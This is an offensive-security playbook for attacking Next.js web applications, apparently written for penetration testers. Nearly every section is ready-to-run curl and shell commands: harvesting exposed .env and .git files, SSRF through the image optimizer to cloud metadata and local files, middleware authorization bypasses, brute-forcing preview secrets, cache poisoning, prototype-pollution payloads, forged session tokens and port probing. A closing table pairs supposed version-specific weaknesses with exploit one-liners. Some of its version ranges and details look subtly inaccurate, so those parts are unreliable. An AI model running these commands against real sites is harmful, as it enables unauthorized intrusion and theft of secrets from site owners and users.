# Next.js Field Playbook

## Fingerprint the Framework and Version

**When to use:** First action on any target with a React/Node signature, before deciding whether App Router or Pages Router is in play. Version gates every later technique.

1. Request the root and capture framework headers and markers.

```bash
curl -sS -D- -o /dev/null https://target.example/ | grep -iE '^(x-powered-by|x-nextjs|x-nextjs-cache|x-vercel|x-matched-path|x-robots|server|etag|vary)'
```

2. Extract the build ID and framework version from the HTML shell.

```bash
curl -sS https://target.example/ | grep -oE '/_next/static/[A-Za-z0-9_-]+/' | head -5
curl -sS https://target.example/ | grep -oE '"buildId":"[^"]+"'
curl -sS https://target.example/ | grep -oE '__NEXT_DATA__' | head -1
```

3. In the App Router, the version string appears in the client chunk bundle; grep it for a `next@`-style marker.

```bash
curl -sS https://target.example/_next/static/chunks/webpack.js | grep -oE 'next@[0-9]+\.[0-9]+\.[0-9]+' | head -3
```

4. Correlate with the package manifest when source is available (see "Read the Lockfile and Manifest").

| Marker | Meaning | Router |
|---|---|---|
| `__NEXT_DATA__` JSON blob | Pages Router | Pages |
| `self.__next_f.push` / flight chunks | App Router / RSC | App |
| `/_next/static/<buildId>/_buildManifest.js` present | Pages Router routes manifest | Pages |
| `/_next/static/<buildId>/_ssgManifest.js` present | SSG page list | Pages |
| `x-nextjs-prerender` header | Static generation active | Both |
| `x-nextjs-cache: HIT/STALE/MISS` | ISR/cache in play | Both |

## Read the Lockfile and Manifest

**When to use:** Whenever you have repository access (source leak, exposed `.git`, CI artifact, container image, backup archive). It yields the exact version, all route files, and the vulnerable dependency set in one pass.

1. Enumerate dependency versions.

```bash
cat package.json | python3 -m json.tool | head -60
grep -A2 -E '"next"' package-lock.json | head -20
grep -E '"next":' yarn.lock -A3
```

2. Map every route file to a URL path.

```bash
find app -name 'page.tsx' -o -name 'page.tsx' -o -name 'page.jsx' | sort
find pages -name '*.tsx' -o -name '*.tsx' | sort
find app -path '*route.ts' -o -path '*route.js' | sort
find pages/api -type f | sort
```

3. Cross-check middleware and rewrites, which decide auth boundaries.

```bash
cat middleware.ts 2>/dev/null
grep -nA20 'rewrites\|redirects\|headers' next.config.js
```

4. Audit dependencies for known-vulnerable versions.

```bash
npm audit --json | python3 -c "import json,sys;d=json.load(sys.stdin);[print(k,v['severity'],v.get('title','')) for k,v in d.get('vulnerabilities',{}).items()]"
```

## Enumerate Routes from the Client Build

**When to use:** No source access. The client-side build manifests are public in every Next.js deployment and list route paths exactly.

1. Pull the build ID from the HTML, then fetch both manifests.

```bash
BUILD=$(curl -sS https://target.example/ | grep -oE '/_next/static/[A-Za-z0-9_-]+/' | head -1 | cut -d/ -f4)
echo "build=$BUILD"
curl -sS "https://target.example/_next/static/$BUILD/_buildManifest.js" | tr ',' '\n' | grep -oE '"/[^"]{1,120}"' | sort -u
curl -sS "https://target.example/_next/static/$BUILD/_ssgManifest.js" | tr ',' '\n' | grep -oE '"/[^"]{1,120}"' | sort -u
```

2. Pull the pages manifest from the App Router equivalent.

```bash
curl -sS "https://target.example/_next/static/$BUILD/_buildManifest.js" -o build.js
grep -oE 'static/[A-Za-z0-9_-]+/pages/[^"]+\.js' build.js | sort -u
```

3. Diff discovered routes against a wordlist of common paths.

```bash
curl -sS "https://target.example/_next/static/$BUILD/_buildManifest.js" | tr ',' '\n' | grep -oE '"/[^"]+"' | tr -d '"' > routes.txt
while read -r p; do
  code=$(curl -sS -o /dev/null -w '%{http_code}' "https://target.example$p")
  echo "$code $p"
done < routes.txt
```

4. Expand dynamic segments with a wordlist; a `[id]` segment leaks identifiers through content differences or status codes.

```bash
for w in admin dashboard user users order orders account settings profile internal; do
  for id in 1 2 0; do
    curl -sS -o /dev/null -w "%{http_code} /api/$w/$id\n" "https://target.example/api/$w/$id"
  done
done
```

## Probe Source Map and Debug Endpoints

**When to use:** When the target serves client bundles. Maps leak original source, `process.env` usage, internal API paths, and server action IDs. Precondition: production build with `productionBrowserSourceMaps: true`, or a mis-set `source-map` flag in webpack config.

1. Discover map files referenced by chunk loaders.

```bash
curl -sS https://target.example/_next/static/chunks/webpack.js | grep -oE '[A-Za-z0-9_.-]+\.js\.map' | sort -u | head -40
```

2. Fetch a map and confirm source content is embedded.

```bash
curl -sS "https://target.example/_next/static/chunks/main-app.js.map" -o main.js.map
python3 -c "import json;d=json.load(open('main.js.map'));print('\n'.join(d.get('sources',[])[:80]))"
```

3. Extract secrets and internal paths from the sources array.

```bash
python3 -c "import json;d=json.load(open('main.js.map'));[print(s) for s in d.get('sourcesContent',[]) if 'process.env' in s or 'api/' in s]" | head -60
```

4. Check the development-only stack frame endpoint. It is enabled only in non-production builds.

```bash
curl -sS "https://target.example/__nextjs_original-stack-frame?isServer=false&file=app%2Fpage.tsx" -D-
```

## Hunt for Exposed Configuration and Environment Files

**When to use:** Default-deny assumption failure check. Next.js ships an ignore template for `.env*`; a deployed repo or misconfigured static root often leaks them anyway.

1. Probe the classic secret-file paths.

```bash
for f in .env .env.local .env.production .env.production.local .env.development .env.development.local .env.test .next/ENVIRONMENT next.config.js next.config.mjs package.json yarn.lock package-lock.json .git/config .git/HEAD; do
  code=$(curl -sS -o "/tmp/out_$(echo $f | tr '/' '_')" -w '%{http_code}' "https://target.example/$f")
  echo "$code $f"
done
```

2. Read any recovered environment file for API and database endpoints.

```bash
cat /tmp/out_.env.local
```

3. Test static-root escape: a `public/` file served at root proves the whole project tree is sometimes published.

```bash
curl -sS -o /dev/null -w '%{http_code}\n' https://target.example/.env
```

4. Check `.git` exposure and extract history.

```bash
curl -sS https://target.example/.git/config
git clone --bare --depth 1 https://target.example/.git /tmp/t.git 2>/dev/null && git --git-dir=/tmp/t.git log --oneline | head
```

5. Check for a leftover `standalone` build output (common in Docker images and CI artifacts).

```bash
for f in .next/standalone/server.js .next/server/app-paths-manifest.json .next/routes-manifest.json .next/prerender-manifest.json .next/server/middleware-manifest.json; do
  echo "== $f"; curl -sS "https://target.example/$f" | head -40
done
```

## Locate and Replay Server Actions

**When to use:** App Router targets, Next.js 14+. Server Actions are POST endpoints accepting an encrypted `Next-Action` header; the action ID is a 40-char hash visible in the client bundle. Precondition: the app defines `"use server"` handlers and does not verify `Origin`/`Next-Action` origin strictly.

1. Extract action IDs from the client build.

```bash
curl -sS https://target.example/_next/static/chunks/app/layout.js | grep -oE 'createServerReference\("[a-f0-9]{40}"' | sort -u
curl -sS "https://target.example/_next/static/chunks/app/page.js" | grep -oE '"[a-f0-9]{40}"' | sort -u | head -20
```

2. Extract action IDs from a source map when available.

```bash
grep -rhoE '[a-f0-9]{40}' /tmp/*.map | sort -u | head -40
```

3. Replay an action with a minimal body. The response body reveals the returned value or error.

```bash
curl -sS -i -X POST https://target.example/ \
  -H 'Content-Type: text/plain;charset=UTF-8' \
  -H 'Next-Action: <ACTION_ID>' \
  -H 'Origin: https://target.example' \
  --data-raw '[]'
```

4. Test for missing origin enforcement by sending a foreign Origin header.

```bash
curl -sS -i -X POST https://target.example/ \
  -H 'Content-Type: text/plain;charset=UTF-8' \
  -H 'Next-Action: <ACTION_ID>' \
  -H 'Origin: https://evil.example' \
  --data-raw '[]'
```

5. Test for missing CSRF/authorization by omitting all identity headers.

```bash
curl -sS -i -X POST https://target.example/ \
  -H 'Content-Type: text/plain;charset=UTF-8' \
  -H 'Next-Action: <ACTION_ID>' \
  --data-raw '[]'
```

## Test RSC Flight Endpoints

**When to use:** App Router targets where pages are server-rendered. The RSC payload can be requested directly with the `RSC` header, bypassing client-side rendering assumptions and sometimes reaching server-only data.

1. Request the RSC payload for a route.

```bash
curl -sS -i https://target.example/dashboard \
  -H 'RSC: 1' \
  -H 'Next-Router-Prefetch: 1'
```

2. Enumerate route segments and observe differing flight payloads and status codes.

```bash
for p in / /dashboard /admin /settings /api/user; do
  echo "== $p"; curl -sS "https://target.example$p" -H 'RSC: 1' | head -c 400; echo
done
```

3. Compare the flight payload with the HTML body to spot data rendered only to the server component.

```bash
curl -sS https://target.example/dashboard -H 'RSC: 1' -o rsc.txt
curl -sS https://target.example/dashboard -o html.txt
diff <(tr ',' '\n' < rsc.txt) <(tr ',' '\n' < html.txt) | head -40
```

## Test Route Handlers and API Routes

**When to use:** Any discovered `app/api/**/route.ts` or `pages/api/**` path. These are ordinary HTTP endpoints: enumerate methods, parameters, and body parsing.

1. Enumerate methods per endpoint.

```bash
for m in GET POST PUT PATCH DELETE HEAD OPTIONS; do
  echo -n "$m "; curl -sS -o /dev/null -w '%{http_code}\n' -X $m https://target.example/api/hello
done
```

2. Send the wrong content type to trigger verbose error output that names the parser and stack frames.

```bash
curl -sS -i -X POST https://target.example/api/hello \
  -H 'Content-Type: application/json' --data-raw '{"a":'
```

3. Test for method-override and content-type confusion.

```bash
curl -sS -i -X POST https://target.example/api/hello \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'X-HTTP-Method-Override: DELETE' --data-raw '_method=DELETE'
```

4. Fuzz query parameters and watch for stack traces or SQL errors.

```bash
for p in id userId q search redirect url next file path; do
  curl -sS "https://target.example/api/hello?$p=1%27" | grep -iE 'error|sql|stack|exception' | head -3
done
```

## Bypass Middleware and Route Protection

**When to use:** When a route returns 401/403 at the edge but the underlying handler still executes logic. Precondition: `middleware.ts` matches on paths, headers, or rewrites rather than protecting the handler itself.

1. Establish the blocked baseline.

```bash
curl -sS -i https://target.example/admin | head -20
```

2. Try path normalization variants that the middleware matcher and the router may parse differently.

```bash
for p in /admin /admin/ /admin// /admin/. /%61dmin /ADMIN /admin%2f /admin%3f /admin/..%2fadmin /_next/../admin; do
  code=$(curl -sS -o /dev/null -w '%{http_code}' "https://target.example$p")
  echo "$code $p"
done
```

3. Try header-based bypasses commonly honored by edge middleware.

```bash
for h in 'X-Forwarded-For: 127.0.0.1' 'X-Original-URL: /admin' 'X-Rewrite-URL: /admin' 'X-Forwarded-Host: localhost' 'X-Forwarded-Prefix: /' 'X-Remote-User: admin'; do
  code=$(curl -sS -o /dev/null -w '%{http_code}' -H "$h" https://target.example/admin)
  echo "$code  $h"
done
```

4. Hit the handler through a path the middleware excludes, such as the static or internal route.

```bash
curl -sS -o /dev/null -w '%{http_code}\n' https://target.example/api/admin
curl -sS -o /dev/null -w '%{http_code}\n' https://target.example/_next/data/<BUILD>/admin.json
```

## Probe the Image Optimization Pipeline

**When to use:** Next.js 11+ with the built-in image loader. `next/image` fetches attacker-supplied URLs on the server. Precondition: the loader is not restricted by `images.domains`/`remotePatterns`, or the allowlist is wide.

1. Confirm the optimizer is mounted.

```bash
curl -sS -o /dev/null -w '%{http_code}\n' "https://target.example/_next/image?url=%2Fpublic%2Flogo.png&w=640&q=75"
```

2. Request an external URL through the optimizer.

```bash
curl -sS -i "https://target.example/_next/image?url=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2F&w=640&q=75" | head -30
```

3. Test redirect-following in the fetch to reach otherwise blocked hosts.

```bash
curl -sS -i "https://target.example/_next/image?url=http%3A%2F%2Fexample.com%2Fredirect%3Fto%3Dhttp%3A%2F%2F127.0.0.1%2F&w=640&q=75" | head -20
```

4. Try internal addresses and protocol variants.

```bash
for u in 'http://127.0.0.1:3000/' 'http://localhost:8080/' 'file:///etc/passwd' 'http://[::1]/' 'http://0x7f000001/'; do
  enc=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=''))" "$u")
  echo "== $u"; curl -sS -o /dev/null -w '%{http_code}\n' "https://target.example/_next/image?url=$enc&w=640&q=75"
done
```

5. Check whether the optimizer caches and serves arbitrary content types back to the client.

```bash
curl -sS -D- -o /dev/null "https://target.example/_next/image?url=http%3A%2F%2Fexample.com%2F&w=640&q=75" | grep -iE 'content-type|x-nextjs-cache'
```

## Abuse the Cache Layer

**When to use:** When responses carry `x-nextjs-cache` or `x-vercel-cache` headers. Cache poisoning lets one visitor's response be replayed to others. Precondition: the cache key omits a request-controlled header.

1. Confirm caching and identify which routes are cacheable.

```bash
for p in / /blog /blog/post-1 /api/posts; do
  echo "== $p"; curl -sS -D- -o /dev/null "https://target.example$p" | grep -iE 'x-nextjs-cache|x-vercel-cache|cache-control|age'
done
```

2. Look for request-controlled values reflected into the cached body.

```bash
curl -sS "https://target.example/?utm_source=POISON-1" | grep -o 'POISON-1'
```

3. Reflect a header into the path to widen the cache key space.

```bash
curl -sS -H 'x-path: /admin' "https://target.example/" | grep -iE 'admin|error' | head -5
```

4. Confirm cross-user replay with a distinct cookie value.

```bash
curl -sS -H 'Cookie: session=probe-aaaaaaaa' "https://target.example/?utm_source=POISON-2" | grep -o 'POISON-2'
curl -sS -H 'Cookie: session=probe-bbbbbbbb' "https://target.example/?utm_source=POISON-2" | grep -o 'POISON-2'
```

## Abuse the Rewrite and Redirect Engine

**When to use:** When `next.config.js` defines `rewrites` with a wildcard target, an external prefix, or a proxy to an internal service. Precondition: rewrites enabled in `next.config.js` and reachable without auth.

1. Enumerate rewrite destinations from source or config leak.

```bash
grep -nA30 'async rewrites' next.config.js
```

2. Probe common wildcard rewrite paths.

```bash
for p in /api/proxy/ /proxy/ /rewrite/ /_next/ /images/ /_next/image /external/ /https/ /http/; do
  code=$(curl -sS -o /dev/null -w '%{http_code}' "https://target.example${p}http://127.0.0.1/")
  echo "$code $p"
done
```

3. Test open redirect through `redirects` and route-handler query parameters.

```bash
for p in "/login?next=https://evil.example" "/api/logout?redirect=https://evil.example" "/?returnUrl=//evil.example"; do
  curl -sS -D- -o /dev/null "https://target.example$p" | grep -iE '^location'
done
```

4. Test SSRF via URL-fetching parameters in route handlers.

```bash
for k in url image src link webhook callback; do
  curl -sS -o /dev/null -w "%{http_code} $k\n" "https://target.example/api/fetch?$k=http%3A%2F%2F127.0.0.1%2F"
done
```

## Check for Prototype Pollution and Object Injection

**When to use:** When request bodies or query strings are merged into config objects without `Object.create(null)` or a schema. Precondition: a Next.js version with a vulnerable merge path (or a custom recursive merge in the app).

1. Fuzz the JSON body for `__proto__` and `constructor.prototype` keys.

```bash
curl -sS -i -X POST https://target.example/api/settings \
  -H 'Content-Type: application/json' \
  --data-raw '{"__proto__":{"polluted":"yes"}}'
curl -sS -i -X POST https://target.example/api/settings \
  -H 'Content-Type: application/json' \
  --data-raw '{"constructor":{"prototype":{"polluted":"yes"}}}'
```

2. Confirm the pollution persisted globally.

```bash
curl -sS https://target.example/api/settings | grep -i polluted
curl -sS -i https://target.example/ | grep -i polluted
```

3. Try pollution through query strings and form encoding.

```bash
curl -sS "https://target.example/api/settings?__proto__[polluted]=yes" | grep -i polluted
curl -sS -X POST https://target.example/api/settings -d '__proto__[polluted]=yes' | grep -i polluted
```

## Enumerate Preview, Draft, and Internal Modes

**When to use:** When the app uses Draft Mode, ISR on-demand revalidation, or the Pages Router `preview`/`resend` APIs. Precondition: the secret token is leaked, weak, or the preview route lacks auth.

1. Test the draft-mode entry points.

```bash
curl -sS -i "https://target.example/api/draft?secret=secret&slug=/admin" | head -20
curl -sS -i "https://target.example/api/preview?secret=secret&slug=/admin" | head -20
```

2. Brute-force weak preview secrets.

```bash
for s in secret preview next-preview mysecret changeme s3cret draft; do
  code=$(curl -sS -o /dev/null -w '%{http_code}' "https://target.example/api/draft?secret=$s&slug=/")
  echo "$code $s"
done
```

3. Probe the on-demand revalidation endpoint. It requires `x-revalidate-secret` or `x-prerender-revalidate` plus the correct key.

```bash
curl -sS -i -X POST "https://target.example/api/revalidate" \
  -H 'Content-Type: application/json' \
  -H 'x-revalidate-secret: <KEY>' \
  --data-raw '{"slug":"/admin"}'
```

4. Check for the dev-only and internal paths.

```bash
for p in /_next/webpack-hmr /_next/development /__nextjs_original-stack-frame /api/_next/development; do
  echo -n "$p "; curl -sS -o /dev/null -w '%{http_code}\n' "https://target.example$p"
done
```

## Assess Client-Side Data Exposure

**When to use:** When the target ships JSON payloads embedded in HTML or flight responses. Precondition: server components or `getServerSideProps` returning fields the UI does not display.

1. Extract and pretty-print the Pages Router data blob.

```bash
curl -sS https://target.example/ | grep -oE '<script id="__NEXT_DATA__"[^>]*>.*?</script>' | sed 's/.*>//;s/<\/script>//' | python3 -m json.tool | head -80
```

2. Search the flight payload for sensitive keys.

```bash
curl -sS https://target.example/ -H 'RSC: 1' | grep -oiE '(email|password|token|secret|apiKey|session|role|isAdmin|userId|ssn|creditCard)[^,}]{0,80}' | head -40
```

3. Look for role and permission fields that drive UI-only gating.

```bash
curl -sS https://target.example/ | grep -oiE '"(role|permissions|isAdmin|plan|subscription)"[^,}]{0,60}' | sort -u
```

4. Check client bundles for embedded API base URLs and keys.

```bash
curl -sS https://target.example/_next/static/chunks/main-app.js | grep -oE 'https?://[A-Za-z0-9._:/-]{4,80}' | sort -u | head -30
curl -sS https://target.example/_next/static/chunks/main-app.js | grep -oE 'AIza[0-9A-Za-z_-]{20,}|sk_live_[0-9a-zA-Z]{10,}|ghp_[0-9A-Za-z]{20,}' | head
```

## Test the Authentication and Session Layer

**When to use:** When an auth provider (Auth.js, NextAuth, custom JWT in a cookie or `__Host-` prefixed cookie) guards routes.

1. Identify cookie names and flags.

```bash
curl -sS -D- -o /dev/null https://target.example/login | grep -iE 'set-cookie'
```

2. Inspect the decoded session token for role and expiry claims.

```bash
python3 - <<'PY'
import base64, json, sys
t = input().strip()
for part in t.split('.')[:2]:
    part += '=' * (-len(part) % 4)
    try:
        print(json.loads(base64.urlsafe_b64decode(part)))
    except Exception as e:
        print('decode-fail', e)
PY
```

3. Test whether the server validates the signature or only decodes the payload.

```bash
curl -sS -i -H 'Cookie: next-auth.session-token=<TAMPERED_JWT>' https://target.example/dashboard | head -20
```

4. Test empty and absent session cookies on protected routes.

```bash
for c in '' 'session=; ' 'session=invalid'; do
  code=$(curl -sS -o /dev/null -w '%{http_code}' -H "Cookie: $c" https://target.example/dashboard)
  echo "$code [$c]"
done
```

## Verify the Deployment Surface

**When to use:** To decide whether further testing is server-side or edge/CDN-side, and whether a WAF sits in front.

1. Compare behavior on the edge hostname and the origin.

```bash
curl -sS -D- -o /dev/null https://target.example/ | grep -iE 'server|cf-ray|x-amz|x-served-by|via'
curl -sS -D- -o /dev/null https://origin.target.example/ | grep -iE 'server|x-powered-by'
```

2. Check for exposed origin infrastructure.

```bash
for h in origin direct internal admin-origin backend app; do
  echo -n "$h "; curl -sS -o /dev/null -w '%{http_code}\n' --resolve "$h.target.example:443:ORIGIN_IP" "https://$h.target.example/" 2>/dev/null
done
```

3. Look for the Node.js runtime on alternate ports.

```bash
for p in 3000 3001 8080 8000 9000 4000; do
  timeout 2 bash -c "echo > /dev/tcp/target.example/$p" 2>/dev/null && echo "open $p"
done
```

4. Check for a leaked container or CI configuration that documents the deployment.

```bash
for f in Dockerfile docker-compose.yml .dockerignore next.config.js vercel.json netlify.toml fly.toml Procfile .github/workflows/deploy.yml; do
  code=$(curl -sS -o /dev/null -w '%{http_code}' "https://target.example/$f")
  echo "$code $f"
done
```

## Recover a Next.js-Specific Vulnerability

**When to use:** When the fingerprint confirms an affected version. Each entry needs its precondition; verify against the vendor advisory for the running build before acting.

| Weakness | Affected builds | Precondition | Action |
|---|---|---|---|
| Middleware authorization bypass via path normalization | 12.0.0 – 12.2.4 | `middleware.ts` protecting a path; requests must reach the origin | `curl -sS -o /dev/null -w '%{http_code}\n' --path-as-is "https://target.example/_next/../admin"` |
| Server Action request validation bypass | 14.0.0 – 14.1.2 | App Router with `"use server"` actions | `curl -sS -i -X POST https://target.example/ -H 'Content-Type: text/plain;charset=UTF-8' -H 'Next-Action: <ID>' --data-raw '[]'` |
| Cache poisoning through `x-now-middleware` / prefetch headers | 13.x/14.x | ISR or CDN caching enabled | `curl -sS -H 'x-now-middleware: 1' -H 'RSC: 1' https://target.example/` and inspect `x-nextjs-cache` |
| Information disclosure via source maps in production | any build with `productionBrowserSourceMaps: true` | map files published | `curl -sS -o /dev/null -w '%{http_code}\n' https://target.example/_next/static/chunks/webpack.js.map` |
| SSRF via image optimizer | 11.x–13.x | `next/image` with remote loader, no `remotePatterns` restriction | `curl -sS "https://target.example/_next/image?url=http%3A%2F%2F127.0.0.1%2F&w=640&q=75"` |
| Prototype pollution in the server request parsing path | 12.x–13.x | `POST` body merged into an object | `curl -sS -X POST https://target.example/api/x -H 'Content-Type: application/json' --data-raw '{"constructor":{"prototype":{"x":1}}}'` |
| DoS via unbounded RSC prefetch payload | 14.x | Unpatched | `curl -sS -H 'Next-Router-State-Tree: %5B%22%22%2C%7B%22children%22%3A%5B%22x%22%2C%7B%7D%5D%7D%5D' https://target.example/` |

## Confirm Findings Before Reporting

**When to use:** End of engagement for each technique, to convert a version match into a proven issue.

1. Prove the vulnerable behavior with a minimal, reversible request.

```bash
curl -sS -i "https://target.example/_next/image?url=http%3A%2F%2F127.0.0.1%2F&w=640&q=75" | head -20
```

2. Establish the negative control on an unaffected path.

```bash
curl -sS -i "https://target.example/_next/image?url=%2Flogo.png&w=640&q=75" | head -20
```

3. Record the exact request, response headers, and affected build ID.

```bash
curl -sS -D- -o /dev/null https://target.example/ | grep -iE 'x-nextjs|x-powered-by|^server'
```

4. Clean up state-changing probes: revert any mutated setting, delete created objects, and invalidate the revalidation cache you triggered.

```bash
curl -sS -X DELETE https://target.example/api/probe-created-id -H 'Cookie: session=<OWNER_SESSION>'
```
